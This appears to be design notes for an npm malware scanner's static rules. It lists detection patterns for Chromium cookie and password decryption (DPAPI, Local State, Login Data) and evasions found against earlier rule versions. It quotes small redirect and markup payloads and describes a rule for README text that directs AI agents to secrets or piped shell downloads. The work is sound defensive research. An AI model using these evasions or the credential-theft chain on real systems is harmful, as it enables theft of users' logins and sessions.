  runs) made test vectors in `test/vectors.py` and wrapped attachments in `.eml`/`.vcf`
  fixtures MEDIUM 3. E3 now counts the volume outside byte arrays and wrapped runs
  (`EncodedBlob.placed_volume`; the volume's explanation says how much of it they hold); an
  array or wrapped run that decodes to code or a program escalates by E1 and counts. A quoted
  base64 literal in `test/x.py` is still raised, as before v6.
- **`static.html-redirector` v5 (round1-5, round1-21).** See ast.md: a function handed on by
  name (`addEventListener("submit", send)`, `setTimeout(go)`, `window.onload = go`) runs as an
  inline one does in a library's page script, and a bare `location = ...` counts only as an
  assignment (in JavaScript by the tree; in markup after a statement's end, a brace, a
  parenthesis or `>`).
- **`util.jsonsafe` (round1-17).** After a prefix deep enough to make `json.loads` raise
  `RecursionError`, `_shallow`'s string token failed at every later unescaped `"` of an
  unterminated string and rescanned to the end: `\"` x 40,000 took 7.6 s. An unterminated
  string now runs to the end once. Every manifest and JSON-looking reader goes through it.
- **Not measured** on live data or a replay. round1-2 and round1-5 can only add findings;
  round1-21 and round1-22 only remove; round1-13 and round1-17 change no output on the tests.

## Review round 2 of the fix loop (2026-12-24)

This section has the Stage 2 items of the second review, which covered round 1's own changes.
The Stage 3 items (including `static.html-redirector`'s handlers and wrappers, round2-5 and
round2-23) are in [ast.md](ast.md#review-round-2-of-the-fix-loop-2026-12-24). Tests are in
`tests/rules/test_round1_rules.py` and `tests/ecosystems/npm/test_round1_npm.py` (the
`round2-N` comments). Each reproduction fails at `2ae2ce7` (round 1), and the twins pass both
there and here. See [decision 0038, addendum 2026-12-24 (round 2)](../decisions/0038-per-package-guards.md).

- **`static.self-publish` v5 (round2-3).** v4's tie between a stringify and the write was
  fragile. It counted a `JSON.stringify(` only in the nearest `name =` before it, with no `;`
  anywhere in the raw text between, within 300 characters. These rewrites of the W18
  republisher all cut it:
  - `data += JSON.stringify(p)`.
  - A `;` inside a string (`'/*;*/' + JSON.stringify(p)`).
  - 310 spaces of padding.
  - A nested assignment (`(s = 1, JSON.stringify(p))`).
  - A default parameter.
  - An array later joined (`fs.writeFileSync("package.json", parts.join(""))`).

  The stringify's whole statement now ties it. That is any `name =` or compound `name +=` to
  a name the write is given, from the statement's start to the stringify. Statements are
  ended by a `;` or a block's `{` outside strings, templates and comments (`_statements`), at
  most `MAX_STATEMENT` (4,096) characters back. A name handed to the write as a call
  (`parts.join("")`) is given. A stringify in another statement (R8-17's minified helpers)
  still feeds nothing.
- **`static.html-redirector` v6, bare `location=` (round2-17).** v5's markup rule required a
  statement's end right before the name. These forms all slipped past it:
  - `location=` after a new line or a block comment.
  - `location=` after a comma, after `else` or `do`.
  - `location=` inside an event attribute's quote (`onerror="location=..."`) or after
    `javascript:`.
  - The same markup or code held in a JavaScript string or template (`innerHTML = '<img
    onerror="location=...">'`, `setTimeout("location=...")`).

  `_statement_start` now reads back over spaces, new lines and comments to one of these
  ends. Inside a JavaScript string or template, the markup rule applies from the string's
  start. A `location=` in a query string, an attribute's text or prose still navigates
  nowhere (twins).
- **Not measured** on live data or a replay. Both can only add findings.

## Review round 3 of the fix loop (2026-12-24)

This section has the Stage 2 items of the third review, which covered round 2's own changes.
The Stage 3 items (including `static.html-redirector`'s page reach, round3-3 and round3-17)
are in [ast.md](ast.md#review-round-3-of-the-fix-loop-2026-12-24). Tests are in
`tests/rules/test_round1_rules.py`, `tests/rules/test_self_publish.py` and
`tests/ecosystems/npm/test_round1_npm.py` (the `round3-N` comments). Each reproduction fails
at `30fb234` (round 2), and the twins pass both there and here. See
[decision 0038, addendum 2026-12-24 (round 3)](../decisions/0038-per-package-guards.md).

- **`static.self-publish` v6.**
  - Statements (round3-5): v5 ended a stringify's statement at the nearest `{` and read a
    regular expression's `;` or `) {` as code. A stringify returned from an inline function
    in the written name's value (`(() => { return JSON.stringify(p); })()`, `[0].map(() => {
    return ... }).join("")`) and one after `.replace(/;/g, "")` were cut. `_statements` now
    keeps a stack of frames (parentheses, blocks, objects) and a regular expression is one
    lexeme; a `return` statement is followed out to the statement that holds its function,
    up to `MAX_RETURNS` (4) functions and `MAX_NESTING` (512) open brackets (deeper ones are
    counted only).
  - Cost (round3-13): the lexeme pattern read an unterminated string again from each escaped
    quote (quadratic: 100,000 took minutes). It is possessive now: a string ends at its
    line's end, a template or comment at the file's; 100,000 escaped quotes take well under
    3 s.
  - Noise (round3-21): a minifier's helper bound to a name (`const b=e=>JSON.stringify(e)`,
    `var b=function(e){...}`) fed every write given `b`. A declarator of a function value is
    no longer a name the stringify feeds.
- **`static.html-redirector` v7, bare `location=`.**
  - Recall (round3-8): v6 required a statement end before `location=`, so `top==self&&
    location=...`, `x||location=`, `c?location=...:0`, `void location=` and `await` hid a
    redirect. In code a page runs, a bare `location=` now counts after anything but a
    member's `.`, a name or a declaration (`_code_site`).
  - Noise (round3-23): v6 read a `location=` at a line's start in any text a page held: a
    help text, a config template, a docs string or prose. It now counts only in a `<script>`
    body, an event attribute, a `javascript:` URL, or a JavaScript string that is code (given
    to `setTimeout`, `eval`, `Function`, directly or through the name a declarator or an
    assignment gives it) or markup (written into a page, or holding a `<script>` or an
    `on*=` handler). Script bodies are indexed once per file (`_Markup`).
  - Cost: each site looks back at most `MAX_TAG_LOOKBACK` (4,096) characters for its tag,
    and a string's use is read once.
- **Not measured** on live data or a replay. round3-5 and -8 can only add findings; round3-21
  and -23 only remove them.

## Browser credential decryption (`static.browser-credential-decrypt`, 2026-12-26)

[Decision 0039](../decisions/0039-browser-credential-decrypt.md). `sysverify@2.0.10` (DataDog,
OSV-labelled) ships `bin/chrome_cookies.ps1`, which reads `Local State`'s
`os_crypt.encrypted_key`, unprotects it with DPAPI and decrypts the `Cookies` database's `v10`
values with AES-256-GCM. Step 4 scored it 3 (three generic LOWs). The rule
(`rules/browser_credentials.py`) fires when one file names all three parts of Chromium's
chain, on any platform:

| Part | Windows | macOS | Linux |
|---|---|---|---|
| master key (`KEY`) | `Local State` with `encrypted_key` or `os_crypt` | a `Safe Storage` keychain item | a `Safe Storage` secret-service entry, or the literal `peanuts` |
| what unprotects it (`UNPROTECT`) | DPAPI (`ProtectedData]::Unprotect`, `ProtectedData.Unprotect`, `CryptUnprotectData`, `win32crypt`, `dpapi`) | `find-generic-password` / `FindGenericPassword` | libsecret, `secretstorage`, `secret-tool`, KWallet, `org.freedesktop.secrets`; `saltysalt` (PBKDF2) on both |
| store or its decryption (`STORE`) | `Cookies` as a path (`Network\Cookies`, `"Cookies"`), `encrypted_value`, `Login Data` / `password_value`, `Web Data` / `card_number_encrypted`, AES-GCM, a `v10`/`v11` prefix (also as `0x76 ... 0x31 ... 0x30`) | the same, and AES-128-CBC | the same |

- **Reading.** Every pattern ignores case. A file goes further only when its lower-cased text
  has a gate word (`GATE`: a master key, `encrypted_key` / `os_crypt`, or an unprotect word):
  one case-sensitive pass. In any file, the text as written counts when an unprotect and a
  store sit within 16 KiB of a master key's mention (and `Local State`'s key field too). In a
  file of at most 256 KiB whose text lacks a part, the missing part is looked for in the text
  with adjacent literals joined (`"Local " + "State"`, `"Local " + 'State'`) and in Stage 2's
  decoded strings (`rules.signatures.decoded_strings`: base64 literals of 16+ characters,
  javascript-obfuscator arrays, XOR tables), anywhere in the file; the explanation then says
  the file hides part of the chain.
- **At any distance** (review of the rule, 2026-12-26). The 16 KiB window made padding an
  evasion: 17 KB of comments between the key and the unprotect call, or 2,100 `dpapi` words
  before the chain (past the 2,000 positions read), and sysverify's script gave nothing. The
  parts only a decryptor names (`STRONG_KEY`, `STRONG_UNPROTECT`, `STRONG_STORE`: `Local
  State` with `os_crypt`, a browser's `Safe Storage` item (`Chrome`, `Edge`, `Brave`, ...)
  or `peanuts`; an unprotect
  call (`ProtectedData]::Unprotect`, `CryptUnprotectData`), `find-generic-password` or
  `saltysalt`; a `Network\Cookies` path, `encrypted_value`, `Login Data`, `password_value` or
  `card_number_encrypted`) now count anywhere in the file, in the text as written, in a file
  of at most 256 KiB also in its joined and decoded strings, and in a larger file that names
  one of them also with its literals joined. The words an ordinary file has (`dpapi`,
  AES-GCM, a `/Cookies` path, libsecret, an app's own `Safe Storage` item, `encrypted_key`)
  still count only within 16 KiB, so `dsh-connect-doubao-plus`'s error classifier and UI
  strings stay apart, and so does `dsh-agy-link`'s 770 KB `CHANGELOG.md` ("losing its local
  state", `find-generic-password`, "Antigravity Safe Storage", `Login Data` hundreds of
  kilobytes apart: the first build of this change fired on it, LOW as documentation). The review also
  found two `\s*` around an optional token (`ProtectedData\s*\]?\s*::`, the joint
  `(["'])\s*\+?\s*\1`): 200,000 spaces took minutes; each `\s*` is now followed by a token it
  can't match (`test_whitespace_runs_take_linear_time`), and literals of either quote are
  joined.
- **Evidence.** One match per file, at the unprotect call (`ProtectedData]::Unprotect`,
  `CryptUnprotectData`, `find-generic-password`), else the first unprotect, key or store.
  Since v2 (2026-12-27) a line of code comes first: the call in code, else an unprotect, key
  or store word in code, and a comment (a line that starts as one, a `//` after code, a
  `/* */` or `<# #>` block that opens its line) only when no code names a part. Live, 5 of
  the 70 files the rule fired on moved from a comment to the call or the key's line:
  `getalfred`'s `scripts/browser.ts` (line 22, a comment naming `find-generic-password`, to
  its `execFile('/usr/bin/security', ['find-generic-password', ...])` at 216) and
  `marketing-cli`'s three cookie providers (a comment naming `saltysalt` to the `pbkdf2Sync`
  call; one naming `find-generic-password` to the `Safe Storage` item); the 65 others are
  unchanged, and so is the cost (1.02 / 1.08 s at v1 and v2 on `1remote`'s 2.6 MB bundle).
  The explanation names the parts by fixed labels, so a release that keeps the same chain has the
  same explanation and is "not new" (LOW, weight 1) against its previous release; in
  documentation, tests and examples nothing loads it is LOW as every Stage 2 match.
- **Benign shapes stay MEDIUM** (cookie exporters, session importers for browser automation,
  password-manager importers, forensic tools): rare, and what a reviewer should see. The
  finding says what the file does, not that it is malware.
- **Measured** (decision 0039): every tarball of step 4's replay copy (55 runs, 67.74
  feed-hours, 140,819 tarballs, 20.2 M files) as a new package: fires on 52 tarballs of 16
  packages, all real Chromium cookie or credential decryptors (AI-agent browsing skills,
  cookie importers, Cursor token tools, web-AI wrappers). Against their previous releases, 2
  to 4 are new reports (`@gunish-goyal/zurl@5.0.0`, `@zjk01/dsh-connect-all@0.1.0`; maybe
  `@sleds/cli@0.1.133`, `cursor-switch@1.2.2`): 0.7 to 1.4 a day. `sysverify@2.0.10`
  through the evaluation's sample reader and Stage 1-2: MEDIUM at `bin/chrome_cookies.ps1`
  line 31, score 3 -> 6, reported. The DataDog benign samples and an offline replay were not
  run (ticks back to back).
- **Measured again at `6c84787`** (after the review fixes; devlog 2026-12-26, "two rules for
  the sysverify shape"). The feed-hours above were wrong: the copy's 55 runs are 55.24
  feed-hours, the 51 step 4 replayed 50.47. The whole copy (140,819 tarballs) as new
  packages: 52 tarballs of 17 packages (`@dezignerdrugz/first-steps-forward`'s Chromium cookie
  import added), all real decryptors. Each release in the 51 runs against step 4's own
  decision on it (`final-36ce583`): 17 ship the file unchanged, 6 keep the chain (LOW), 2 never
  reach Stage 2 (gate 1 dropped `@sleds/cli@0.1.133` and `cursor-switch@1.2.2`; their tarballs
  are in the copy as the next release's base), and **3 become reports**: the new packages
  `@zjk01/dsh-connect-all@0.1.0` and `@gunish-goyal/zurl@5.0.0` (MEDIUM; step 4 dropped both at
  gate 3 with 3) and `@infinyt/1remote@3.0.81`, whose LOW "not new" finding (weight 1, not in
  `GENERIC_LOW`) takes a LOW-only score of 5 to `REPORT_SCORE`. **3 items in 50.47 feed-hours,
  1.43 a day** (0.95 without the LOW one). DataDog `baseline-1217`: 0 of the 879 benign
  samples with files; 5 of the tuning half's 1,725 malicious (`sysverify@2.0.10`, the only
  step-4 miss, and `pgserve@1.1.11`-`1.1.14`'s `scripts/check-env.js`, already reported).
- **Its LOW is in `GENERIC_LOW`** (decision 0039 addendum, 2026-12-27): the rule's LOW is
  Stage 2's demotion ("not new", documentation, tests), as `static.sensitive-path`'s, so it
  shares `GENERIC_LOW_CAP` and can't lift a LOW-only score into a report
  (`@infinyt/1remote@3.0.81`: its LOW-only 5 now stays 5); the MEDIUM counts in full. Live
  that leaves the 2 MEDIUM items, **0.95 a day**.
- **Cost.** 0.07 s on a 12 MB file with no gate word (`static.sensitive-path`: 0.03 s); about
  2 s for a 12 MB bundle that names a master key and a gate word. The search at any distance
  adds about 0.3 s to a 12 MB synthetic bundle with a gate word (0.05 -> 0.30 s without a
  master key, 3.47 -> 3.89 s with one; a loaded VM) and 0.4 s to an 11 MB binary that names
  `Local State` (4.64 -> 5.05 s).

## Small rules for live misses (step 4 M3, 2026-12-28)

[Decision 0045](../decisions/0045-small-rules-for-live-misses.md): five narrow checks for 12
OSV-labelled live misses of 2026-12-17..27 that no rule described (fixes 2, 5, 6 and 7 of
`notes/step4/live-misses-2026-12-27.md`). Four are Stage 2 rules (table rows above); the fifth
is Stage 3's fold ([ast.md](ast.md#numbers-folded-into-an-address-extractor-v34-step-4-m3)).

- **Registry probes** (`npm.manifest.markup` MEDIUM, `npm.artifact.path-traversal` HIGH;
  `ecosystems/npm/rules/probes.py`). bebiks' six releases put `javascript:` URLs in the link
  fields and `<script>`/`onerror=`/`<iframe srcdoc>` in the description, the `readme` field, an
  RST raw block, `README.html` and a Markdown README, and a tar member at
  `package/../../../../tmp/...`. Both are artifact rules: they read the registry's manifest,
  the tarball's (`readme` lives only there) and the root readme files. The path-traversal rule
  reads what `extract_tar_gz` skipped (`ArtifactTree.skipped`, reason "unsafe path"): the
  extractor still refuses the member.
- **Agent-directed text** (`agent.package-instructions` MEDIUM;
  `ecosystems/npm/rules/agent_text.py`). Stage 3's `agent.hostile-instructions` reads agent
  files install code copies; `forge-webapp-helpers@1.0.6` has no hook and puts its order in
  the README and description. Gate 2 drops an update that only changes those, so the rule is
  in Stage 2. Only strong forms: an order to the agent next to a flag, secret or credential
  file, the environment, a named shell tool or a download piped into a shell
  (`lang/agent_config.agent_directed`).
- **A program decrypted with a key it holds** (`static.decrypt-executable` MEDIUM;
  `rules/decrypt_executable.py`). `raster-decode@1.0.0` has no hook, so a Stage 3 rule would
  not read its `main`; a file rule reads every text file Stage 2 reads. The calls are found
  from the gate words (`decipher`, `decrypt`, `aes.new`) and `DECRYPT` is matched around each:
  a regex with leading alternatives over a whole file cost ~50 ms a MiB.

### WhatsApp links and group joins (`static.channel-follow-on-connect` v2, step 4 M3)

`mzazibaileys` 2.3.0-2.3.2 (`lib/Mzazi/autoConnect.js`) join a group and follow a channel on
`connection.update` open, both by invite link: `groupAcceptInvite(code)` with the code a helper
cuts from a `https://chat.whatsapp.com/<code>` default, `newsletterFollow(id)` with the id read
from `https://whatsapp.com/channel/<id>`. v1 knew only `\d{15,22}@newsletter` JIDs. v2 takes
either link as the fixed argument, follows `const`/`let`/`var` names whose initialiser names a
link or an already bound name (`DERIVED`, up to 3 rounds: `const inviteCode =
extractGroupInviteCode(process.env.X ?? DEFAULT_GROUP_INVITE)`, an environment default as in
v1), and counts `groupAcceptInvite` / `groupAcceptInviteV4` with
the follow calls. A link the user passes or the code only prints still gives nothing. The rule
is carried to follow-ons alone since `STAGE_VERSION` 34 (`FOLLOW_ON_ALONE`).

### Measured (replay copy, 2026-12-28)

Every npm tarball of step 4's replay copy (55 runs, 50.5 feed-hours, 140,819 tarballs) as a
new package, each rule's own check, every fire read (`/tmp/m3work/scripts/scan_m3.py`): with
the rules as shipped, markup 17 fires (bebiks and `@c0r73xxnpm01/h331-probe`, all probes),
path traversal 2 (bebiks), channel v2 6 (known forks, all reported live), the address fold
1 and decrypt 1 (the misses themselves), agent text 0; **0 benign**. The first build had 8
benign markup fires (a README's `<script src>` widget, `javascript:void(0)` links, an
`onerror="this.style.display='none'"` fallback) and 9 benign agent-text fires ("an agent
should read ... ~/.ssh", a `<system>` path placeholder, "Instructions for Claude Desktop");
each narrowing is a test. `funnel replay` reports all 12 misses. Numbers and tick time in the
decision.

### The registry as a program host (`static.binary-drop`, step 4 M4)

[Decision 0046](../decisions/0046-engagement-hijack-and-binary-drop.md). `@cynb666/taffy-ver`
(MAL-2026-22214) and `@tfnb666/taffy-ver` (MAL-2026-22353) publish, every few hours, a Windows
program (`taffy_vN.exe`) and a `ver.txt` with its version, hash, signature and a hex `blob`:
a launcher's update channel, with nothing for npm to run. Gate 2 saw no code change and every
rule scored it 0.

The rule reads every file's header (`util.formats.program_roles`), never its name, so a program
under any name counts and a `.exe` that holds none doesn't. Any other file must be one
that runs nothing: text, configuration, an encrypted payload (`@tfnb666`'s `.tfp`); one
JavaScript file or script is another package's shape.
Platform packages, the common benign case (one program for one platform, chosen by a parent
package that depends on it), say so in their manifest (`os`, `cpu`): on the replay copy every
platform-named one did, so the name alone exempts nothing. A bundle of one parent's programs
for several platforms, each under a directory naming its platform, is exempt
(`platform_bundle`). Measured in the decision.

## Follows through helpers and server-chosen redirects (2026-12-29)

[Decision 0049](../decisions/0049-channel-redirect-after-labelled.md), for `@gwnshop/zapo@1.1.0`
and `z123-gate@1.0.4`.

**`static.channel-follow-on-connect` v3.** `follow(id)`, `joinNewsletter`, `joinChannel` and
`joinGroup` count with a fixed id. A follow with no listener or timer within 1,200 characters
before it counts when one in the same file starts it (`lang/listeners.py`): the file is read once,
and the rule goes from each listener for a connect event (`connection.update`, `connection`,
`connect`, `open`, `ready`, `authenticated`, ...; a string, or a constant that holds or names one),
`ev.process` or timer to the named functions used in it, and on to those they use, at most 8 deep.
An opt-in in front of any call on the way exempts it, and a listener just before a named function
that nothing starts doesn't count. The id may be in a variable, a property (`CFG.channel`), an
element (`CHANNELS[i]`) or a callback's parameter. 2 MiB of files are followed for one package; past
that a listener or timer anywhere in the file is enough, and the finding says so. The evidence
shows the follow and what starts it.

**`static.html-redirector` v8.** `lang/answers.py` reads one script of at most 64 KiB (a page's
`<script>` elements and `onload` attribute, or a JavaScript file) and wants three things of it:

```mermaid
flowchart LR
  L["literal URL of an<br/>outside host"] --> R["request<br/>fetch, XMLHttpRequest,<br/>$.ajax, axios"]
  R --> A["its answer, through callbacks,<br/>variables and functions"]
  A --> N["navigation<br/>location = answer"]
  S["runs by itself:<br/>load, timer, request callback"] --> N
```

A checkout button does the three steps at the top too, but only when it is clicked: what only a click,
a key or a submitted form starts doesn't count. A click anywhere on the page
(`document.addEventListener("click", go)`) does, unless the handler looks at what was clicked. In a
script that exports something, names of one or two letters start nothing: a minified library uses
each for many functions.

| Asks its server and goes there | Finding |
|---|---|
| when a page loads the script | MEDIUM 3 |
| when the visitor clicks or submits | none |
| the page's own server (`/api/...`, localhost) | none |
| the answer decides whether to go, not where | none |
| the answer completes an address on the page's own site (`"/" + v.latest + "/"`, `"#" + id`), or one written in the file (`"https://host/?code=" + code`) | none |

Measured with the finished rules: the decision has the table.

## Large passive files (`static.embedded-program`, 2026-12-29)

[Decision 0048](../decisions/0048-large-passive-files.md), for `termtint` (a Windows program
after a one-pixel PNG, in base64 inside an 82 MB SVG) and `raster-svg` (an encrypted one in an
86 MB SVG's `<metadata>`). Three parts:

- **The search** (`util/embedded.py`, `ProgramScan`). A file is fed in pieces; 64 bytes are kept
  between them. Raw bytes are matched against the structure of a PE, ELF or Mach-O header (8 or
  more fixed or narrowly bounded bytes, so no chance matches, and the first match decides, so no
  decoys). In text the bytes that aren't base64 characters are dropped and the rest is decoded
  at its four alignments and matched the same way. 2.4 CPU seconds for a 132 MiB SVG.
- **Where it runs.** On every file a partial read doesn't keep, if it is text or an image, a
  font or media (`passive_binary`); on kept files over 16 MiB (once per content); and, through
  `static.encoded-blob` v8, on each image, font or media embedded in a text file as base64,
  which until then its first bytes explained.
- **What is text.** A file under a text's name (`.svg`, `.html`, `.css`, `.txt`, `.map`, ...;
  `util.binary.text_named`) is read and searched as text however few of its first bytes are
  printable, unless it starts with a binary format's magic number.
- **The file rules on text over 64 MiB**: its first and last 2 MiB (`util/excerpt.py`), of every such
  file (at most 19 fit in a read), stored in the re-pack as `excerpt-first/` and `excerpt-last/`. The matches, the
  cache entry and the comparison with the previous release are those of the whole file.

| Found | Finding |
|---|---|
| a program in an image, a font, media or an SVG that is not kept, or over 16 MiB | `static.embedded-program` HIGH 5 |
| the same in any other text (a script, JSON) | `static.embedded-program` MEDIUM 3 |
| a program, or an escalating script after the end, in an embedded image, font or media | `static.encoded-blob` MEDIUM 3 (E1) |
| 4 KiB or more of other bytes after an embedded image's end, or an image whose structure breaks before one | counted in `static.encoded-blob`'s LOW volume |
| 10,000+ encoded characters anywhere in an SVG that has `data-cipher=`, `iv=`, `aes-256-gcm`, ... in its markup | `static.encoded-blob` MEDIUM 3 (E4) |
| 100,000+ in its `<metadata>` that decode to binary data nothing explains, not under C2PA's name | `static.encoded-blob` MEDIUM 3 (E4) |

A program in an embedded image and E4 stay MEDIUM in `docs/` and test paths (`FILE_DEMOTION` 7).

Measured on stored packages with the finished rules: 0 new findings in 16,000 random packages,
600 random partial reads, the 601 largest partial reads and 412,575 text files of 5,000 more
packages. Proven by fixtures only: none of the four tarballs was ever stored, so the shapes come
from their OSV records.

## Known limits

- `static.browser-credential-decrypt` (decision 0039): a part written with escapes
  (`Login\x20Data`), built through a variable in a non-JavaScript file, or built by
  PowerShell's `-f` or `-join` (`'Local {0}' -f 'State'`) is not joined; a decryptor that
  pads its parts more than 16 KiB apart and names only the ordinary ones (a bare `dpapi`,
  libsecret, AES-GCM, a `/Cookies` path) is not one chain; a file over 256 KiB is not
  decoded (only joined, and only when it names a part only a decryptor names); a
  file that hides the key, its field and every unprotect word is not read further (Stage 3's
  folded and decoded strings cover JavaScript); Firefox (`logins.json`, `key4.db`) and Safari
  (`Cookies.binarycookies`) are other chains; a decryptor split over files is not one file's
  chain.
- Review round 3 (2026-12-24): `static.self-publish` follows a `return` out of at most four
  functions and reads a stringify handed through a helper's parameter (`write(n, d)`) only
  by the name the call gives it. `static.html-redirector` reads a JavaScript string as code
  or markup only by the call or property it is given to (directly or through one name), so
  a string handed through an object or a function's parameter navigates nowhere.
- Review round 1 (2026-12-24): `static.html-redirector`'s bare `location = ...` in a page's
  markup is read by the character before it, so a class field after `;` or `}` in an inline
  script still counts. `static.self-publish` v4 ties a stringify to a write only through a
  name the write is given or its own arguments: a stream opened on `package.json` and written
  later (`s.end(JSON.stringify(pkg))`) is not a write.
- `dist.unpackedSize` is declared by the publisher, so an attacker can understate growth to
  skip routing, or overstate size to skip the download. A rule comparing declared and real size
  after download is a candidate.
- Versions over 32 MiB without an install hook, and hooked ones over 1 GiB, are seen by
  Stage 1 only (step 4 W6 streams hookless ones up to 32 MiB; the owner can raise
  `HOOKLESS_STREAM_MAX`), except new, young (14 days) and known-route packages up to 137 MiB
  (decision 0043). An old package padded past 32 MiB and routed only by growth
  (`social-dl@2.4.7`) is still not read. A hook added to a package over 16 MB leaves its hookless base unread
  or read partially, which is no base for a version read whole, so all its files count as
  new (Stage 1 flags the added hook HIGH anyway).
- A partial read does not read binaries (beyond their first 512 bytes), the middle of text over
  64 MB, or text past the 64 MB budget; `static.partial-read` says how much. Since decision 0048
  a plain or base64 native program in that text, or in an image, font or media, is found; any
  other payload there is missed (a script; a program compressed, encrypted or split up).
- A file over 16 MB is read only in its first and last 2 MiB (step 4 W6): a payload in the
  middle is missed, and Stage 3 doesn't parse such a file at all
  (`lang.javascript.MAX_SOURCE_BYTES`). `static.oversized-source` says so on every such file,
  MEDIUM when the install hooks or entry points load it.
- Routing is not what misses most live malware: of the 24 live misses Stage 2 never read that
  could still be fetched, none is reported when read
  ([stage2-routing-recall](../proposals/stage2-routing-recall.md)); since small updates are
  routed, `@atedone/workspace-context` is, through `static.shell-startup`.
- A file that isn't named as code is still binary to Stage 2 when it starts with a binary
  format's magic number or is under 70% printable in its first 8 KB, so a payload behind
  `\x89PNG` or 3 KB of invalid bytes in a comment, in a file a loader `require`s under another
  name (`lib/x.dat`), is skipped by the file rules (step 4 W3). One NUL byte no longer does
  that. Stage 3's parse of loaded files whatever their extension (W8) and the format checks
  (W7) are meant to close it; since fix loop F7 W8 parses a loaded or hook-run file that only
  looks binary (no binary format starts it, or a text-like magic number with no structure
  behind it), so its capabilities are Stage 3's, while Stage 2's text rules still skip it. Text in a legacy 8-bit encoding (KOI8-R, ISO-8859-8 and GBK test
  files in `kiokuko-dsh`'s partial reads) reads under 70% printable and is skipped too, unless
  named as code. On the development slices 9 files that were read became binary (PDF.js
  cmaps, Kotlin build caches, signatures), none of them with a finding.
- `static.self-publish` reads one file with regular expressions: a publisher split over two
  files (the runner in one, the `package.json` rewrite in another), a command built from
  pieces (`"npm " + "publish"`, a template filled at run time), a runner reached through
  `.call`/`.bind` or an object property, a registry `PUT` or `libnpmpublish`, or a manifest
  serialised by a helper (`fs.writeFileSync(f, toJson(pkg))`) is not seen (v3 reads a command
  in a declared variable, a subscripted or renamed runner, `{...pkg, name}` and
  `Object.assign`). A release script that republishes the package under a fixed second name
  fires (live: `@glittering0717/*`' legacy alias, step 4 W18), and so do a per-platform
  publisher (`pkg.name = `@tool/cli-${os}-${cpu}``, each written to `npm/<platform>/`) and a
  scaffolder whose `init` names the new project while a `publish` subcommand runs `npm
  publish` (R8-17 (b) and (c), kept: by text they are the spam that writes copies under
  made-up names; development slices showed none).
- `static.invisible-unicode` (step 4 W21b) counts variation selectors only, in JavaScript and
  TypeScript files: a payload in other invisible code points (tags U+E0000-U+E007F,
  zero-width spaces and joiners, Hangul fillers), in runs shorter than 16, in a `.json` or
  `.md` file the code reads, or decoded by code in another file is not seen.
- `static.html-redirector` v4 reads a library's sites by `lang.at_load`'s reach (above):
  a redirect an exporting script runs only from a handler its HTML names is missed.
- File rules see one file: an opt-in set in another file (`lexzymods-baileys`) or a start-up
  file named in one file and written in another (`@atedone` 0.0.13 on) isn't put together.
- Regular expressions don't understand code: a URL in a comment and one in a `fetch` look the
  same. That is Stage 3's job.

## Safety

Contents are decoded as text with replacement characters and only ever matched against regular
expressions. Evidence snippets are truncated and are untrusted data for any renderer. Files over
16 MB are skipped (`MAX_FILE_BYTES`), and so are binaries that aren't named as code
(`util.binary.looks_binary`; until step 4 W3, any file with a NUL byte in its first 8 KB).
